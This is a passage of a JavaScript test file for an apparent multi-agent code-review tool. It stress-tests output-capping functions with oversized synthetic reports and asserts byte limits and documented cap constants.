  assert.ok(MAX_WAVE_INGEST_OUTPUT_BYTES <= MAX_DEFAULT_JSON_BYTES);
  assert.ok(MAX_WAVE_NEXT_OUTPUT_BYTES <= 2048);
  assert.equal(MAX_FEED_CLI_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.ok(DEFAULT_FEED_MAX_BYTES <= 4096);
  assert.equal(DEFAULT_PACK_STDOUT_MAX_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_PRE_REVIEW_GATE_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_FUNNEL_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_POLICY_ROUTER_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_AUTOFIX_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_BRAINSTORM_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_MODEL_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_FORGE_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_FEEDBACK_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_TOPIC_CHECK_PROMPT_BYTES, 4096);
  assert.equal(MAX_COMMUNITY_SIGNAL_BYTES, 2048);
  assert.equal(MAX_MICROSPARK_DIRECTIVE_BYTES, 512);
  assert.equal(MAX_FORGED_DIRECTIVE_BYTES, 512);
  assert.equal(MAX_TOON_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(DEFAULT_FEED_TOON_MAX_BYTES, DEFAULT_FEED_MAX_BYTES);
  assert.equal(MAX_TOON_DEPTH, 16);

  const bloatedToon = capToonPayload({
    schemaVersion: 1,
    rows: Array.from({ length: 240 }, (_, i) => ({
      id: `T-${i + 1}`,
      path: `src/module_${i}_${'t'.repeat(32)}.js`,
      line: i + 10,
      severity: i % 2 === 0 ? 'high' : 'medium',
    })),
  });
  assert.ok(Buffer.byteLength(bloatedToon, 'utf8') <= MAX_TOON_OUTPUT_BYTES);
  assert.match(bloatedToon, /\ntruncated: true(\n|$)/);

  // Stress-test every runtime capper using its authentic report schema (> 25 KiB -> <= 8 KiB)
  const bloatedSemantic = capSemanticReport({
    source: 'fallback-ast',
    graphPath: null,
    writerSlicesChecked: 4,
    warnings: Array.from({ length: 180 }, (_, i) => ({
      severity: i % 3 === 0 ? 'high' : 'medium',
      kind: 'direct-edge',
      leftSlice: `slice-${i}`,
      rightSlice: `slice-${i + 1}`,
      leftPath: `src/module_${i}.js`,
      rightPath: `src/module_${i + 1}.js`,
      symbols: [`sharedHelperSymbol_${i}_${'x'.repeat(32)}`],
      relation: 'imports',
      community: null,
      advice: 'Merge tightly coupled modules or define an explicit interface boundary first.',
    })),
    truncated: false,
    omittedCount: 0,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedSemantic), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(bloatedSemantic.truncated, true);
  assert.ok(bloatedSemantic.omittedCount > 0);
  assert.ok(bloatedSemantic.warnings.length > 0);

  const bloatedSliceAudit = capSliceAuditReport({
    ok: false,
    handle: 'writer-a',
    baseRef: 'HEAD',
    checkedHandles: ['writer-a'],
    changedFileCount: 160,
    violations: Array.from({ length: 160 }, (_, i) => ({
      kind: 'boundaryViolation',
      path: `src/unowned/file_${i}_${'b'.repeat(48)}.js`,
      ownerHandle: 'writer-a',
      reason: 'Modified file outside declared owns[] boundary',
    })),
    truncated: false,
    omittedCount: 0,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedSliceAudit), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(bloatedSliceAudit.truncated, true);
  assert.ok(bloatedSliceAudit.omittedCount > 0);
  assert.ok(bloatedSliceAudit.violations.length > 0);

  const bloatedSummary = capSummaryReport({
    schemaVersion: 1,
    backend: 'node:sqlite',
    global: {
      totalEvents: 250,
      acceptedSlices: 200,
      rejectedSlices: 50,
      totalRetries: 30,
      medianDurationMs: 1200,
      p95DurationMs: 4800,
      totalTokensIn: 500000,
      totalTokensOut: 120000,
      totalCostUsd: 1.25,
      costPerAcceptedSliceUsd: 0.00625,
    },
    flashmobs: Array.from({ length: 140 }, (_, i) => ({
      flashmobSlug: `fm-${i}-${'p'.repeat(40)}`,
      totalEvents: 10,
      acceptedSlices: 8,
      rejectedSlices: 2,
      totalRetries: 1,
      medianDurationMs: 1100,
      totalCostUsd: 0.05,
    })),
    truncated: false,
    omittedCount: 0,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedSummary), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(bloatedSummary.truncated, true);
  assert.ok(bloatedSummary.omittedCount > 0);
  assert.ok(bloatedSummary.flashmobs.length > 0);

  const bloatedRecommend = capRecommendReport({
    schemaVersion: 1,
    backend: 'node:sqlite',
    sampleSize: 200,
    sliceSizing: {
      flaggedSlices: Array.from({ length: 80 }, (_, i) => ({
        personaId: `neckbeard-${i}`,
        filesOwnedCount: 15,
        rejectionRate: 0.45,
        detail: `Oversized slice ${'s'.repeat(60)}`,
      })),
    },
    reviewerPairing: {
      matrix: [],
      recommendedPairings: Array.from({ length: 60 }, (_, i) => ({
        writerFamily: `family-a-${i}`,
        verifierFamily: `family-b-${i}`,
        rejectionRate: 0.25,
      })),
    },
    recommendations: Array.from({ length: 120 }, (_, i) => ({
      kind: 'slice-sizing',
      severity: 'warn',
      title: `Split oversized slice ${i}`,
      detail: `Observed elevated retry/rejection rate across ${'d'.repeat(80)}`,
    })),
    truncated: false,
    omittedCount: 0,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedRecommend), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(bloatedRecommend.truncated, true);
  assert.ok(bloatedRecommend.omittedCount > 0);

  const bloatedBoardAudit = capBoardAuditReport({
    flashmob: 'stress-board',
    boardPath: '.crew/flashmob/stress-board/board.md',
    postCount: 142,
    readyToLand: false,
    gates: {
      disjointOwnership: false,
      verified1to4: false,
      idempotentBoard: false,
    },
    missingWorkers: Array.from({ length: 80 }, (_, i) => `worker-${i}-${'w'.repeat(20)}`),
    missingVerifiers: Array.from({ length: 80 }, (_, i) => `verifier-${i}-${'v'.repeat(20)}`),
    unverifiedSlices: Array.from({ length: 80 }, (_, i) => `slice-${i}-${'s'.repeat(20)}`),
    reviewRoundsExceeded: [],
    unknownSenders: Array.from({ length: 140 }, (_, i) => ({
      postNumber: i + 2,
      from: `spoof-${i}-${'z'.repeat(20)}`,
      to: 'coordinator',
    })),
    truncated: false,
    omittedCount: 0,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedBoardAudit), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(bloatedBoardAudit.truncated, true);
  assert.ok(bloatedBoardAudit.omittedCount > 0);

  const bloatedDoctor = capDoctorReport({
    schemaVersion: 1,
    ok: false,
    enclaveMode: false,
    harness: { host: 'antigravity', source: 'env' },
    antigravity1xClean: false,
    tools: {},
    graph: { present: false },
    telemetry: { present: false },
    datasets: {},
    warnings: Array.from({ length: 160 }, (_, i) => ({
      code: `WARN_${i}`,
      severity: i % 2 === 0 ? 'error' : 'warn',
      location: `plugin/path_${i}`,
      message: `Doctor warning ${i}: ${'w'.repeat(70)}`,
    })),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedDoctor), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(bloatedDoctor.truncated, true);
  assert.ok(bloatedDoctor.omittedCount > 0);

  const bloatedInstall = capInstallReport({
    schemaVersion: 1,
    platform: 'darwin',
    dryRun: true,
    checkOnly: true,
    managers: ['brew', 'cargo'],
    summary: { total: 100, alreadyInstalled: 0, installed: 0, wouldInstall: 100, failed: 0, manualRequired: 0 },
    results: Array.from({ length: 100 }, (_, i) => ({
      id: `tool-${i}`,
      name: `Tool ${i}`,
      category: 'telemetry',
      binaries: [`bin-${i}`],
      installed: false,
      action: 'would-install',
      manager: 'brew',
      command: `brew install tool-${i}-${'x'.repeat(80)}`,
    })),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedInstall), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  // Runtime MCP payload fencing cap check (> 20 KiB untrusted payload -> <= 8 KiB fenced output)
  const fenced = fenceExternalMcpPayload('A'.repeat(20 * 1024), { source: 'github-issue' });
  assert.ok(Buffer.byteLength(fenced.fenced, 'utf8') <= MAX_DEFAULT_JSON_BYTES + 256);
  assert.equal(fenced.truncated, true);

  // Hermetic live runDoctor on the repo itself (isolated HOME/XDG/CREW_CONFIG_DIR) must stay <= 8 KiB & 1x-clean
  const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'cfm-guardrails-home-'));
  t.after(() => fs.rmSync(tmpHome, { recursive: true, force: true }));
  const isolatedEnv = {
    PATH: process.env.PATH || '',
    HOME: tmpHome,
    USERPROFILE: tmpHome,
    XDG_CONFIG_HOME: path.join(tmpHome, '.config'),
    CREW_CONFIG_DIR: path.join(tmpHome, '.config', 'crew'),
  };
  const liveDoctor = runDoctor({ cwd: ROOT, env: isolatedEnv });
  assert.ok(
    Buffer.byteLength(JSON.stringify(liveDoctor), 'utf8') <= MAX_DEFAULT_JSON_BYTES,
    'live runDoctor({ cwd: ROOT }) exceeded 8 KiB',
  );
  assert.equal(liveDoctor.antigravity1xClean, true);
  assert.equal(liveDoctor.ok, true);

  // Stress-test ZTCP cappers + live CLI --json commands against hard <= 8192 UTF-8 byte stdout caps
  const bloatedWaveNext = capWaveNextReport({
    schemaVersion: 1,
    flashmob: 'stress-wave',
    boardPath: '.crew/flashmob/stress-wave/board.md',
    state: 'resolve_pushbacks',
    round: 2,
    maxRounds: 3,
    readyToLand: false,
    pendingWorkers: Array.from({ length: 120 }, (_, i) => `worker-${i}-${'w'.repeat(24)}`),
    pendingVerifiers: Array.from({ length: 120 }, (_, i) => `verifier-${i}-${'v'.repeat(24)}`),
    pushbacks: Array.from({ length: 80 }, (_, i) => ({
      postNumber: i + 2,
      from: 'edgelord-redteam',
      targetWorker: `worker-${i}`,
      digest: `Pushback detail ${i}: ${'p'.repeat(120)}`,
    })),
    gates: { disjointOwnership: true, verified1to4: false, idempotentBoard: true },
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedWaveNext), 'utf8') <= MAX_WAVE_NEXT_OUTPUT_BYTES);

  const bloatedContextPack = capContextPack({
    schemaVersion: 1,
    graphSource: 'static-import-fallback',
    sliceHandle: 'neckbeard',
    targets: Array.from({ length: 80 }, (_, i) => ({
      path: `src/sub_${i}/module_${i}.js`,
      lines: 200,
      bytes: 6400,
      trustBoundary: i % 2 === 0,
      exports: Array.from({ length: 12 }, (__, j) => `L${j + 1}: export function helper_${i}_${j}_${'x'.repeat(24)}()`),
      deps: [`src/sub_${i}/dep_${i}.js`],
      rdeps: [`src/sub_${i}/caller_${i}.js`],
    })),
    deps: Array.from({ length: 80 }, (_, i) => ({ path: `src/dep_${i}.js`, lines: 80, bytes: 2048, exports: ['L1: export const X = 1'] })),
    rdeps: Array.from({ length: 80 }, (_, i) => ({ path: `src/caller_${i}.js`, lines: 90, bytes: 2400, exports: [] })),
    testFiles: Array.from({ length: 60 }, (_, i) => `test/module_${i}.test.js`),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedContextPack), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  const bloatedGate = capPreReviewGateReport({
    schemaVersion: 1,
    passed: false,
    bounceToWriter: true,
    handle: 'neckbeard',
    metrics: { changedFiles: 120, addedLines: 2500, deletedLines: 100 },
    checks: { ownership: { passed: false }, budget: { passed: false }, staticSecurity: { passed: false }, testCommand: { passed: true } },
    blockingIssues: Array.from({ length: 150 }, (_, i) => ({
      check: 'static-security',
      kind: 'unsafe-shell',
      severity: 'critical',
      path: `src/bad_${i}_${'f'.repeat(30)}.js`,
      line: i + 1,
      reason: `Forbidden sink ${i}: ${'r'.repeat(80)}`,
    })),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedGate), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  const bloatedFunnelStage0 = capStage0Output({
    schemaVersion: 1,
    name: 'stress-funnel',
    promotedToFunnel: true,
    totalFiles: 240,
    totalBytes: 4800000,
    totalLines: 96000,
    hasWebUi: false,
    truncated: false,
    subsystemCount: 120,
    subsystems: Array.from({ length: 120 }, (_, i) => ({
      id: `src-sub-${i}`,
      label: `src/sub_${i}`,
      fileCount: 2,
      totalBytes: 40000,
      treeHash: 'a'.repeat(64),
      riskScore: 42,
      sourceCount: 1,
      sinkCount: 1,
      cryptoCount: 0,
      trustBoundaryFiles: [`src/sub_${i}/a.js`],
    })),
    crossSubsystemEdges: Array.from({ length: 140 }, (_, i) => ({ from: `src-sub-${i}`, to: `src-sub-${i + 1}`, weight: 3 })),
    directBypassSignals: {
      sourceToSinkChains: Array.from({ length: 80 }, (_, i) => ({
        id: `CHAIN-${i}`,
        crossSubsystem: true,
        source: { file: `src/sub_${i}/a.js`, line: 10, kind: 'http-input' },
        sink: { file: `src/sub_${i}/sink.js`, line: 25, kind: 'child_process', severity: 'critical' },
        hopCount: 3,
      })),
    },
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedFunnelStage0), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.equal(typeof capFunnelPlanOutput, 'function');
  assert.equal(typeof capPrPlanOutput, 'function');

  const bloatedFunnelPlan = capFunnelPlanOutput({
    schemaVersion: 1,
    stage: 2,
    name: 'stress-funnel-stage2',
    host: 'codex',
    waveCount: 40,
    microSpark: {
      enabled: true,
      active: true,
      mode: 'auto',
      triggerStage: 'stage1_to_stage2',
      recommendedLenses: ['propellerhead', 'rainmaker', 'tinfoil'],
      reason: 'Cross-subsystem trust boundary seam',
    },
    waves: Array.from({ length: 40 }, (_, i) => ({
      wave: i + 1,
      flashmob: `stress-funnel-stage2-w${i + 1}`,
      bucket: 'architecture-and-security',
      subsystems: [`src-sub-${i}`],
      plan: {
        name: `stress-funnel-stage2-w${i + 1}`,
        members: Array.from({ length: 6 }, (__, j) => ({
          handle: `specialist-${i}-${j}`,
          personaId: 'propellerhead',
          kind: 'worker',
          writes: false,
          owns: [`src/sub_${i}/file_${j}_${'x'.repeat(40)}.js`],
          brief: `Inspect subsystem ${i} file ${j}: ${'b'.repeat(220)}`,
        })),
      },
    })),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedFunnelPlan), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.ok(bloatedFunnelPlan.microSpark && bloatedFunnelPlan.microSpark.active === true);

  const bloatedPrPlan = capPrPlanOutput({
    schemaVersion: 1,
    stage: 'pr-plan',
    mode: 'incremental-pr-review',
    name: 'stress-pr-plan',
    host: 'codex',
    baseRef: 'HEAD~1',
    hasWebUi: false,
    microSpark: {
      enabled: true,
      active: true,
      mode: 'auto',
      triggerStage: 'stage1_to_stage2',
      recommendedLenses: ['propellerhead', 'rainmaker', 'tinfoil'],
    },
    prScope: {
      changedFileCount: 90,
      changedFiles: Array.from({ length: 90 }, (_, i) => `src/sub_${i}/changed_${i}_${'c'.repeat(28)}.js`),
      mutatedSubsystems: Array.from({ length: 50 }, (_, i) => `src-sub-${i}`),
      neighborSubsystems: Array.from({ length: 40 }, (_, i) => `src-neighbor-${i}`),
      impactedSubsystems: Array.from({ length: 90 }, (_, i) => `src-impact-${i}`),
      affectedChainCount: 0,
      affectedChains: [],
    },
    stage1: { stage: 1, waveCount: 12, waves: [] },
    stage2: {
      stage: 2,
      waveCount: 12,
      microSpark: {
        enabled: true,
        active: true,
        mode: 'auto',
        triggerStage: 'stage1_to_stage2',
        recommendedLenses: ['propellerhead', 'rainmaker', 'tinfoil'],
      },
      waves: [],
    },
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedPrPlan), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.ok(bloatedPrPlan.microSpark && bloatedPrPlan.microSpark.active === true);
  assert.ok(bloatedPrPlan.stage2 && bloatedPrPlan.stage2.microSpark && bloatedPrPlan.stage2.microSpark.active === true);

  const bloatedRoute = capPolicyRouteOutput({
    schemaVersion: 1,
    ok: true,
    taskType: 'feature',
    recommendedTopology: 'flashmob-lean',
    recommendedModelTier: 'frontier',
    microSpark: {
      enabled: true,
      active: true,
      mode: 'auto',
      triggerStage: 'post_rainmaker_cutline',
      recommendedLenses: ['rainmaker', 'propellerhead'],
      directiveBytes: 420,
      estimatedTokens: 105,
    },
    reasons: Array.from({ length: 140 }, (_, i) => `Routing signal ${i}: ${'s'.repeat(90)}`),
    metrics: {
      targetFileCount: 100,
      targetFiles: Array.from({ length: 100 }, (_, i) => `src/area_${i}/target_${i}_${'t'.repeat(24)}.js`),
      subsystems: Array.from({ length: 60 }, (_, i) => `src/area_${i}`),
    },
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedRoute), 'utf8') <= MAX_DEFAULT_JSON_BYTES);
  assert.ok(bloatedRoute.microSpark);
  assert.equal(bloatedRoute.microSpark.directiveBytes, 420);
  assert.equal(bloatedRoute.microSpark.estimatedTokens, 105);

  const bloatedBrainstorm = capBrainstormOutput({
    schema: 'crew.brainstorm.v1',
    name: 'stress-brainstorm',
    scoringDisabled: true,
    readinessScore: null,
    rankedIdeas: Array.from({ length: 120 }, (_, i) => ({
      id: `IDEA-${String(i + 1).padStart(2, '0')}`,
      kind: 'first_principles',
      breaksAssumptions: ['A1', 'A2'],
      title: `High-resonance reframe ${i}: ${'r'.repeat(80)}`,
      pitch: `Detailed pitch ${i}: ${'p'.repeat(160)}`,
      effort: 'med',
      resonanceCount: 120 - i,
    })),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedBrainstorm), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  const bloatedAutofix = capAutofixOutput({
    schemaVersion: 1,
    ok: true,
    dryRun: true,
    filesChecked: 200,
    filesFormatted: Array.from({ length: 180 }, (_, i) => `src/fmt_${i}_${'m'.repeat(36)}.js`),
    toolsRun: ['prettier', 'eslint'],
    skippedReasons: Array.from({ length: 80 }, (_, i) => `Skipped reason ${i}: ${'k'.repeat(60)}`),
    elapsedMs: 12.5,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedAutofix), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  for (const ztcpCliArgs of [
    ['pack', '--files', 'lib/flashmob.js', '--cwd', ROOT, '--json'],
    ['route', '--task-type', 'bugfix', '--files', 'lib/flashmob.js', '--cwd', ROOT, '--json'],
    ['autofix', '--dry-run', '--files', 'lib/flashmob.js', '--cwd', ROOT, '--json'],
    ['agent', 'list', '--cwd', ROOT, '--json'],
    ['telemetry', 'share', 'status', '--json'],
    ['telemetry', 'share', 'preview', '--json'],
    ['feedback', 'status', '--cwd', ROOT, '--json'],
  ]) {
    const cliOut = runCli(ztcpCliArgs, { cwd: ROOT, env: isolatedEnv });
    assert.equal(cliOut.ok, true, `CLI "${ztcpCliArgs.join(' ')}" must succeed`);
    assert.ok(
      Buffer.byteLength(cliOut.stdout, 'utf8') <= MAX_DEFAULT_JSON_BYTES,
      `CLI "${ztcpCliArgs.join(' ')}" stdout exceeded ${MAX_DEFAULT_JSON_BYTES} B`,
    );
  }

  const bloatedForge = capForgeOutput({
    ok: true,
    schema: 'crew.agent.v1',
    agents: Array.from({ length: 90 }, (_, i) => ({
      id: `forged-agent-${i + 1}`,
      handle: `ForgedAgent${i + 1}`,
      code: 'FA',
      domain: 'finance.forensic-accounting',
      archetype: 'investigator',
      invariants: Array.from({ length: 8 }, (__, j) => `Invariant ${i}-${j}: ${'x'.repeat(110)}`),
    })),
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedForge), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  const bloatedFeedback = capFeedbackOutput({
    ok: true,
    schema: 'crew.domain-nomination.v1',
    agentId: 'forensic-auditor',
    domain: 'finance.forensic-accounting',
    archetype: 'investigator',
    toolingNeed: 'optional',
    issueTitle: '[Domain Nomination] finance.forensic-accounting',
    issueUrl: `https://github.com/openasocket/CrewFlashMob/issues/new?body=${'x'.repeat(2400)}`,
    markdown: `## Nomination\n${'- bullet '.concat('y'.repeat(120), '\n').repeat(120)}`,
    redactedTemplate: `${'- rule '.concat('z'.repeat(120), '\n').repeat(120)}`,
  });
  assert.ok(Buffer.byteLength(JSON.stringify(bloatedFeedback), 'utf8') <= MAX_DEFAULT_JSON_BYTES);

  const cleanSignal = serializeAllowlistedCommunitySignal(
    buildAnonymizedCommunitySignal({ configDir: isolatedEnv.CREW_CONFIG_DIR, env: isolatedEnv })
  );
  assert.ok(Buffer.byteLength(cleanSignal.json, 'utf8') <= MAX_COMMUNITY_SIGNAL_BYTES);
  assert.equal(cleanSignal.byteLength, Buffer.byteLength(cleanSignal.json, 'utf8'));
});

test('docs/LIMITS-AND-CAPS.md + AGENTS.md enforce two-axis cap discipline and prevent cap-mirror regressions', () => {
  const limitsDocPath = path.join(ROOT, 'docs', 'LIMITS-AND-CAPS.md');
  assertNoAncestorSymlinks(limitsDocPath, 'docs/LIMITS-AND-CAPS.md', ROOT);
  const st = fs.lstatSync(limitsDocPath);
  assert.equal(st.isSymbolicLink(), false);
  assert.equal(st.isFile(), true);
  assert.ok(st.size > 1024, 'docs/LIMITS-AND-CAPS.md must document canonical limits & calculation rules');

  const agentsMd = fs.readFileSync(path.join(ROOT, 'AGENTS.md'), 'utf8');
  assert.match(agentsMd, /docs\/LIMITS-AND-CAPS\.md/, 'AGENTS.md must reference docs/LIMITS-AND-CAPS.md');

  const { DEFAULT_AGENT_TURN_LIMITS } = require('../lib/harness');
  const { DEFAULT_TIMEOUT_MS } = require('../lib/agent-runner');
  const { MAX_BOARD_FILE_BYTES: WAVE_BOARD_BYTES } = require('../lib/wave-driver');
  const { MAX_CLAIMS_FILE_BYTES, MAX_CLAIMS_CLI_OUTPUT_BYTES, MAX_CLAIMS_COUNT } = require('../lib/claim-ledger');
  const { DEFAULT_REPAIR_WAVE_BUDGET, MAX_REPAIR_WAVE_BUDGET } = require('../lib/turn-cap-control');
  const {
    MAX_SOURCE_FILE_BYTES,
    DEFAULT_MAX_EXPORT_BYTES,
    CEILING_MAX_EXPORT_BYTES,
    MAX_HTTP_EXPORT_BYTES,
    MAX_INDEX_INLINE_PREVIEW_BYTES,
    MAX_EXPORT_CLI_JSON_BYTES,
  } = require('../lib/evidence-bundle');
  const {
    MAX_RESOURCE_CONFIG_BYTES,
    MAX_RESOURCE_LIMITS_CLI_BYTES,
  } = require('../lib/resource-limits');
  const {
    MAX_LESSONS_OUTPUT_BYTES,
    MAX_LESSONS_DIRECTIVE_BYTES,
    MAX_LESSONS_FILE_BYTES,
    MAX_LESSON_LINE_BYTES,
    MAX_LESSONS_COUNT,
  } = require('../lib/lessons-store');
  const { MAX_FORGED_DIRECTIVE_BYTES: PROMPT_COMPILER_FORGED_DIRECTIVE_BYTES } = require('../lib/prompt-compiler');
  const { MAX_FORGED_SLICES_PER_PLAN: FLASHMOB_FORGED_SLICES_CAP } = require('../lib/flashmob');
  const { MAX_FORGED_EVENTS_FILE_BYTES } = require('../lib/hq-telemetry');

  const forgeContractPath = path.join(ROOT, 'docs', 'DOMAIN-FORGE-CONTRACT.md');
  assertNoAncestorSymlinks(forgeContractPath, 'docs/DOMAIN-FORGE-CONTRACT.md', ROOT);
  const forgeSt = fs.lstatSync(forgeContractPath);
  assert.equal(forgeSt.isSymbolicLink(), false);
  assert.equal(forgeSt.isFile(), true);
  assert.ok(forgeSt.size > 1024, 'docs/DOMAIN-FORGE-CONTRACT.md must lock Domain Forge & Privacy-First Feedback caps');

  const toonContractPath = path.join(ROOT, 'docs', 'TOON-FORMAT-CONTRACT.md');
  assertNoAncestorSymlinks(toonContractPath, 'docs/TOON-FORMAT-CONTRACT.md', ROOT);
  const toonSt = fs.lstatSync(toonContractPath);
  assert.equal(toonSt.isSymbolicLink(), false);
  assert.equal(toonSt.isFile(), true);
  assert.ok(toonSt.size > 1024, 'docs/TOON-FORMAT-CONTRACT.md must lock TOON encode-only caps & invariants');

  const limitsDocText = fs.readFileSync(limitsDocPath, 'utf8');
  assert.match(limitsDocText, /MAX_TOON_OUTPUT_BYTES/, 'docs/LIMITS-AND-CAPS.md must document MAX_TOON_OUTPUT_BYTES');
  assert.match(limitsDocText, /MAX_TOON_DEPTH/, 'docs/LIMITS-AND-CAPS.md must document MAX_TOON_DEPTH');

  // Axis A: CLI JSON & TOON stdout ceilings stay strictly at 8 KiB
  assert.equal(MAX_TOON_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(DEFAULT_FEED_TOON_MAX_BYTES, 4096);
  assert.equal(MAX_TOON_DEPTH, 16);
  assert.equal(MAX_CLAIMS_CLI_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_EXPORT_CLI_JSON_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_RESOURCE_LIMITS_CLI_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_LESSONS_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_FORGE_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_FEEDBACK_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_TOPIC_CHECK_PROMPT_BYTES, 4096);
  assert.equal(MAX_COMMUNITY_SIGNAL_BYTES, 2048);
  assert.equal(MAX_LESSONS_DIRECTIVE_BYTES, 512);
  assert.equal(MAX_FORGED_DIRECTIVE_BYTES, 512);
  assert.equal(PROMPT_COMPILER_FORGED_DIRECTIVE_BYTES, MAX_FORGED_DIRECTIVE_BYTES);
  assert.equal(MAX_INDEX_INLINE_PREVIEW_BYTES, 256 * 1024);

  // Axis B: Disk/export/ledger/turn caps mirror canonical CrewFlashMob constants (no silent shrink regressions)
  assert.equal(MAX_RESOURCE_CONFIG_BYTES, 16 * 1024);
  assert.equal(MAX_MICROSPARK_CONFIG_BYTES, 16 * 1024);
  assert.equal(MAX_FORGED_AGENT_FILE_BYTES, 16 * 1024);
  assert.equal(MAX_SHARING_CONFIG_BYTES, 16 * 1024);
  assert.equal(MAX_CUSTOM_AGENTS_PER_TIER, 128);
  assert.equal(MAX_FORGED_SLICES_PER_PLAN, 4);
  assert.equal(FLASHMOB_FORGED_SLICES_CAP, MAX_FORGED_SLICES_PER_PLAN);
  assert.equal(MAX_BRAINSTORM_SESSION_BYTES, 1024 * 1024);
  assert.ok(
    MAX_FORGED_EVENTS_FILE_BYTES >= 4 * 1024 * 1024 && MAX_FORGED_EVENTS_FILE_BYTES >= WAVE_BOARD_BYTES,
    `MAX_FORGED_EVENTS_FILE_BYTES (${MAX_FORGED_EVENTS_FILE_BYTES}) must mirror 4 MiB canonical board/lessons ceiling`
  );
  assert.ok(
    MAX_BRAINSTORM_BOARD_BYTES >= 4 * 1024 * 1024 && MAX_BRAINSTORM_BOARD_BYTES >= WAVE_BOARD_BYTES,
    `MAX_BRAINSTORM_BOARD_BYTES (${MAX_BRAINSTORM_BOARD_BYTES}) must mirror 4 MiB canonical board ceiling`
  );
  assert.ok(MAX_BRAINSTORM_IDEAS >= 1000, 'MAX_BRAINSTORM_IDEAS must mirror MAX_TOTAL_FINDINGS (1000)');
  assert.ok(
    MAX_CLAIMS_FILE_BYTES >= 4 * 1024 * 1024 && MAX_CLAIMS_FILE_BYTES >= WAVE_BOARD_BYTES,
    `MAX_CLAIMS_FILE_BYTES (${MAX_CLAIMS_FILE_BYTES}) must mirror 4 MiB canonical board ceiling`
  );
  assert.ok(
    MAX_LESSONS_FILE_BYTES >= 4 * 1024 * 1024 && MAX_LESSONS_FILE_BYTES >= WAVE_BOARD_BYTES,
    `MAX_LESSONS_FILE_BYTES (${MAX_LESSONS_FILE_BYTES}) must mirror 4 MiB canonical board ceiling`
  );
  assert.equal(MAX_LESSON_LINE_BYTES, 4096);
  assert.ok(MAX_CLAIMS_COUNT >= 1000, 'MAX_CLAIMS_COUNT must mirror MAX_TOTAL_FINDINGS (1000)');
  assert.ok(MAX_LESSONS_COUNT >= 1000, 'MAX_LESSONS_COUNT must mirror MAX_TOTAL_FINDINGS (1000)');
  assert.ok(MAX_SOURCE_FILE_BYTES >= 64 * 1024 * 1024, 'MAX_SOURCE_FILE_BYTES must mirror funnel-audit 64 MiB cap');
  assert.ok(DEFAULT_MAX_EXPORT_BYTES >= 256 * 1024 * 1024, 'DEFAULT_MAX_EXPORT_BYTES must stay >= 256 MiB');
  assert.ok(CEILING_MAX_EXPORT_BYTES >= 512 * 1024 * 1024, 'CEILING_MAX_EXPORT_BYTES must stay >= 512 MiB');
  assert.ok(MAX_HTTP_EXPORT_BYTES >= 64 * 1024 * 1024, 'MAX_HTTP_EXPORT_BYTES must stay >= 64 MiB');
  assert.ok(
    DEFAULT_REPAIR_WAVE_BUDGET.maxTurns >= DEFAULT_AGENT_TURN_LIMITS.verifier,
    `Repair wave default maxTurns (${DEFAULT_REPAIR_WAVE_BUDGET.maxTurns}) must not drop below verifier baseline (${DEFAULT_AGENT_TURN_LIMITS.verifier})`
  );
  assert.equal(MAX_REPAIR_WAVE_BUDGET.maxTurns, DEFAULT_AGENT_TURN_LIMITS.hardMax);
  assert.ok(
